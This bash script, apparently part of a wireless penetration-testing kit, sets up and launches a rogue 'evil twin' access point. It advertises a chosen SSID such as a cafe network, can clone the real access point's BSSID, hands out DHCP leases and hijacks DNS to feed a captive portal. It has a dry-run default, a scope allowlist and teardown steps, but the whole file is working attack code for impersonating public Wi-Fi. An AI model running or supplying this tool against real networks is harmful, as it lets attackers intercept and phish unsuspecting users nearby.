#!/usr/bin/env bash
# fakeap.sh — render + launch a hostapd/dnsmasq rogue AP (evil twin) on a scoped SSID.
# Default: DRY-RUN. Config files are rendered either way; nothing is launched
# and no interface is modified until --go.
set -euo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=lib/common.sh
source "$HERE/lib/common.sh"

USAGE='Usage: fakeap.sh --iface IFACE --ssid SSID [options]

  --iface IFACE        wireless interface for the rogue AP (e.g. wlan0)
  --ssid SSID          SSID to advertise; checked against ALLOWED_SSIDS
  --channel CH         channel, default 6 (5 GHz auto-selects hw_mode=a)
  --beacon-int N       beacon interval in TU, default 100 (20..1000)
  --country CC         two-letter country code, default US
  --open               open network, default (matches most cafe Wi-Fi)
  --wpa2               WPA2-PSK instead of open
  --passphrase STR     WPA2 passphrase, 8..63 chars (required with --wpa2)
  --gateway IP         rogue gateway, default 10.0.0.1 (/24)
  --dhcp-start IP      first DHCP lease, default x.y.z.10
  --dhcp-end IP        last DHCP lease, default x.y.z.200
  --lease TIME         DHCP lease time, default 12h
  --clone-bssid MAC    also spoof the target BSSID (must be in scope)
  --txpower DBM        fixed TX power, default 20
  --take-dns           stop systemd-resolved if port 53 is busy (restored by teardown)
  --run-dir DIR        reuse a run directory
  --go                 execute (default: dry-run)
  -h, --help           this text

Example:
  sudo bin/fakeap.sh --iface wlan0 --ssid "Cafe-Free-WiFi" --channel 6 \
       --clone-bssid de:ad:be:ef:00:01 --go'

IFACE=""; SSID=""; CHANNEL=6; BEACON=100; COUNTRY="US"
AUTH_MODE="open"; PASSPHRASE=""
GW="10.0.0.1"; DHCP_START=""; DHCP_END=""; LEASE="12h"
CLONE_BSSID=""; TXPOWER=20; TAKE_DNS=0; RUN_DIR_ARG=""

while (( $# )); do
  case "$1" in
    --iface)       IFACE="${2:?}"; shift 2 ;;
    --ssid)        SSID="${2:?}"; shift 2 ;;
    --channel)     CHANNEL="${2:?}"; shift 2 ;;
    --beacon-int)  BEACON="${2:?}"; shift 2 ;;
    --country)     COUNTRY="${2:?}"; shift 2 ;;
    --open)        AUTH_MODE="open"; shift ;;
    --wpa2)        AUTH_MODE="wpa2"; shift ;;
    --passphrase)  PASSPHRASE="${2:?}"; shift 2 ;;
    --gateway)     GW="${2:?}"; shift 2 ;;
    --dhcp-start)  DHCP_START="${2:?}"; shift 2 ;;
    --dhcp-end)    DHCP_END="${2:?}"; shift 2 ;;
    --lease)       LEASE="${2:?}"; shift 2 ;;
    --clone-bssid) CLONE_BSSID="$(norm_mac "${2:?}")"; shift 2 ;;
    --txpower)     TXPOWER="${2:?}"; shift 2 ;;
    --take-dns)    TAKE_DNS=1; shift ;;
    --run-dir)     RUN_DIR_ARG="${2:?}"; shift 2 ;;
    --go)          set_go; shift ;;
    --dry-run)     set_dry; shift ;;
    -h|--help)     printf '%s\n' "$USAGE"; exit 0 ;;
    *)             usage_die 2 "unknown argument: $1"$'\n\n'"$USAGE" ;;
  esac
done

[[ -n "$IFACE" ]] || usage_die 2 "missing --iface"$'\n\n'"$USAGE"
[[ -n "$SSID" ]] || usage_die 2 "missing --ssid"$'\n\n'"$USAGE"
validate_iface "$IFACE"
validate_ssid "$SSID"
validate_channel "$CHANNEL"
[[ "$BEACON" =~ ^[0-9]+$ ]] || die "--beacon-int must be an integer"
(( BEACON >= 20 && BEACON <= 1000 )) || die "--beacon-int must be 20..1000"
[[ "$COUNTRY" =~ ^[A-Za-z]{2}$ ]] || die "--country must be two letters"
COUNTRY="${COUNTRY^^}"
[[ "$TXPOWER" =~ ^[0-9]+$ ]] || die "--txpower must be an integer"
(( TXPOWER >= 1 && TXPOWER <= 30 )) || die "--txpower must be 1..30 dBm"
validate_gateway "$GW"
[[ "$GW" == *.*.*.0 ]] && die "gateway cannot end in .0: $GW"
[[ "$GW" == *.*.*.255 ]] && die "gateway cannot end in .255: $GW"

if [[ "$AUTH_MODE" == wpa2 ]]; then
  [[ -n "$PASSPHRASE" ]] || die "--wpa2 requires --passphrase"
  n=$(printf '%s' "$PASSPHRASE" | wc -c)
  if (( n < 8 || n > 63 )); then
    [[ "$PASSPHRASE" =~ ^[0-9a-fA-F]{64}$ ]] || die "WPA2 passphrase must be 8..63 chars (or 64 hex)"
  fi
else
  [[ -z "$PASSPHRASE" ]] || warn "passphrase ignored in --open mode"
fi

prefix="${GW%.*}"
DHCP_START="${DHCP_START:-$prefix.10}"
DHCP_END="${DHCP_END:-$prefix.200}"
validate_gateway "$DHCP_START"; validate_gateway "$DHCP_END"
[[ "${DHCP_START%.*}" == "$prefix" && "${DHCP_END%.*}" == "$prefix" ]] \
  || die "DHCP range must be inside $prefix.0/24"
[[ "$LEASE" =~ ^[0-9]+[smhdw]?$ ]] || die "invalid --lease: $LEASE"

mode_banner
require_root
scope_load
assert_ssid_in_scope "$SSID"
[[ -n "$CLONE_BSSID" ]] && assert_bssid_in_scope "$CLONE_BSSID"

check_cmd hostapd "install hostapd"
check_cmd dnsmasq "install dnsmasq"

RUN_DIR="$(new_run_dir fakeap "$RUN_DIR_ARG")"
set_current_link "$RUN_DIR"
mkdir -p "$RUN_DIR/config" "$RUN_DIR/ctrl"
chmod 700 "$RUN_DIR/config" "$RUN_DIR/ctrl"
set_current_link "$RUN_DIR"
log "run dir: $RUN_DIR"

for pf in hostapd.pid dnsmasq.pid; do
  if [[ -f "$RUN_DIR/$pf" ]] && validate_pid_alive "$(cat "$RUN_DIR/$pf" 2>/dev/null || echo 0)"; then
    die "$pf already running in $RUN_DIR — run teardown.sh first."
  fi
done

HW_MODE="g"; (( CHANNEL > 14 )) && HW_MODE="a"

esc() { printf '%s' "$1" | sed -e 's/[\\&|]/\\&/g'; }

HOSTAPD_CONF="$RUN_DIR/config/hostapd.conf"
DNSMASQ_CONF="$RUN_DIR/config/dnsmasq.conf"

sed -e "s|@IFACE@|$(esc "$IFACE")|g" \
    -e "s|@SSID@|$(esc "$SSID")|g" \
    -e "s|@CHANNEL@|$CHANNEL|g" \
    -e "s|@HW_MODE@|$HW_MODE|g" \
    -e "s|@BEACON_INT@|$BEACON|g" \
    -e "s|@COUNTRY@|$COUNTRY|g" \
    -e "s|@CTRL_DIR@|$(esc "$RUN_DIR/ctrl")|g" \
    -e "s|@WPA_LINES@|wpa=0|g" \
    "$TPL_DIR/hostapd.conf.tmpl" > "$HOSTAPD_CONF"

if [[ "$AUTH_MODE" == wpa2 ]]; then
  sed -i 's/^wpa=0$/wpa=2/' "$HOSTAPD_CONF"
  {
    printf 'wpa_key_mgmt=WPA-PSK\n'
    printf 'rsn_pairwise=CCMP\n'
    printf 'wpa_passphrase=%s\n' "$PASSPHRASE"
  } >> "$HOSTAPD_CONF"
fi
chmod 600 "$HOSTAPD_CONF"

sed -e "s|@IFACE@|$(esc "$IFACE")|g" \
    -e "s|@GW@|$GW|g" \
    -e "s|@NETMASK@|255.255.255.0|g" \
    -e "s|@RANGE_START@|$DHCP_START|g" \
    -e "s|@RANGE_END@|$DHCP_END|g" \
    -e "s|@LEASE@|$LEASE|g" \
    "$TPL_DIR/dnsmasq.conf.tmpl" > "$DNSMASQ_CONF"
chmod 600 "$DNSMASQ_CONF"

ok "rendered $HOSTAPD_CONF"
ok "rendered $DNSMASQ_CONF"
if (( CHANNEL >= 52 && CHANNEL <= 64 )) || (( CHANNEL >= 100 && CHANNEL <= 144 )); then
  warn "channel $CHANNEL is a DFS channel; hostapd may need CAC and could refuse to start."
fi
log "SSID='$SSID' ch=$CHANNEL hw_mode=$HW_MODE auth=$AUTH_MODE beacon=${BEACON}TU clone=${CLONE_BSSID:-none}"

# Read-only state capture is safe in dry-run; live interface changes are gated.
if command -v ip >/dev/null 2>&1 && ip link show dev "$IFACE" >/dev/null 2>&1; then
  save_iface_state "$RUN_DIR" "$IFACE"
elif ! is_dry; then
  die "interface $IFACE does not exist"
fi

write_meta "$RUN_DIR" \
  "FAKEAP_IFACE=$(printf '%q' "$IFACE")" \
  "FAKEAP_GW=$(printf '%q' "$GW")" \
  "FAKEAP_SSID=$(printf '%q' "$SSID")" \
  "FAKEAP_CHANNEL=$(printf '%q' "$CHANNEL")"

if command -v nmcli >/dev/null 2>&1; then
  nm_state="$(nmcli -t -f DEVICE,STATE dev status 2>/dev/null | awk -F: -v d="$IFACE" '$1==d{print $2; exit}' || true)"
  case "$nm_state" in
    connected|disconnected|connecting)
      warn "NetworkManager manages $IFACE ($nm_state); hostapd may fail or the MAC may revert."
      warn "  consider: nmcli dev set $IFACE managed no   (then teardown.sh --restore-nm)"
      ;;
  esac
fi

dns_busy() {
  command -v ss >/dev/null 2>&1 || return 1
  ss -lunH 2>/dev/null | awk '{print $5}' | grep -qE '(^|:|\])53$'
}

RESTORE_RESOLVED=0
if dns_busy; then
  warn "UDP/53 is already in use on this host."
  if (( TAKE_DNS )); then
    check_cmd systemctl
    log "will stop systemd-resolved for the engagement (teardown restarts it)"
    run_cmd systemctl stop systemd-resolved
    RESTORE_RESOLVED=1
  else
    if is_dry; then
      warn "dry-run continues; --go would need --take-dns or a free port 53."
    else
      die "port 53 busy — re-run with --take-dns, or free it manually."
    fi
  fi
fi
[[ "$RESTORE_RESOLVED" == 1 ]] && write_meta "$RUN_DIR" "RESTORE_RESOLVED=1"

if [[ -n "$CLONE_BSSID" ]]; then
  log "cloning BSSID $CLONE_BSSID onto $IFACE (original MAC restored by teardown.sh)"
  run_cmd ip link set dev "$IFACE" down
  run_cmd ip link set dev "$IFACE" address "$CLONE_BSSID"
  run_cmd ip link set dev "$IFACE" up
else
  run_cmd ip link set dev "$IFACE" up
fi

# hostapd brings the AP up; dnsmasq starts after the gateway address exists.
if ! run_cmd hostapd -B -P "$RUN_DIR/hostapd.pid" -f "$RUN_DIR/hostapd.log" "$HOSTAPD_CONF"; then
  die "hostapd failed to start — see $RUN_DIR/hostapd.log"
fi
if ! is_dry; then
  for _ in $(seq 1 20); do
    if ip link show dev "$IFACE" 2>/dev/null | grep -q 'state UP'; then break; fi
    sleep 0.25
  done
fi

if is_dry; then
  run_cmd ip addr add "$GW/24" dev "$IFACE"
elif ! ip -o addr show dev "$IFACE" 2>/dev/null | grep -qw "${GW}/24"; then
  run_cmd ip addr add "$GW/24" dev "$IFACE"
else
  log "address $GW/24 already present on $IFACE"
fi

if ! run_cmd dnsmasq --conf-file="$DNSMASQ_CONF" --pid-file="$RUN_DIR/dnsmasq.pid" --log-facility="$RUN_DIR/dnsmasq.log"; then
  die "dnsmasq failed to start — see $RUN_DIR/dnsmasq.log"
fi

if command -v iw >/dev/null 2>&1; then
  run_cmd iw dev "$IFACE" set txpower fixed $((TXPOWER * 100))
else
  warn "iw not found — TX power left at driver default"
fi

if ! is_dry; then
  if validate_pid_alive "$(cat "$RUN_DIR/hostapd.pid" 2>/dev/null || echo 0)"; then
    ok "hostapd running (pid $(cat "$RUN_DIR/hostapd.pid"))"
  else
    die "hostapd failed — see $RUN_DIR/hostapd.log"
  fi
  if validate_pid_alive "$(cat "$RUN_DIR/dnsmasq.pid" 2>/dev/null || echo 0)"; then
    ok "dnsmasq running (pid $(cat "$RUN_DIR/dnsmasq.pid"))"
  else
    die "dnsmasq failed — see $RUN_DIR/dnsmasq.log"
  fi
fi

cat >&2 <<EOF

Next: start the captive portal (DNS is already hijacked to $GW by dnsmasq):
  sudo bin/portal.sh --iface $(printf '%q' "$IFACE") --gateway $(printf '%q' "$GW") --ssid $(printf '%q' "$SSID") --run-dir $(printf '%q' "$RUN_DIR") --go

Teardown:
  sudo bin/teardown.sh --go --run-dir $(printf '%q' "$RUN_DIR")
EOF
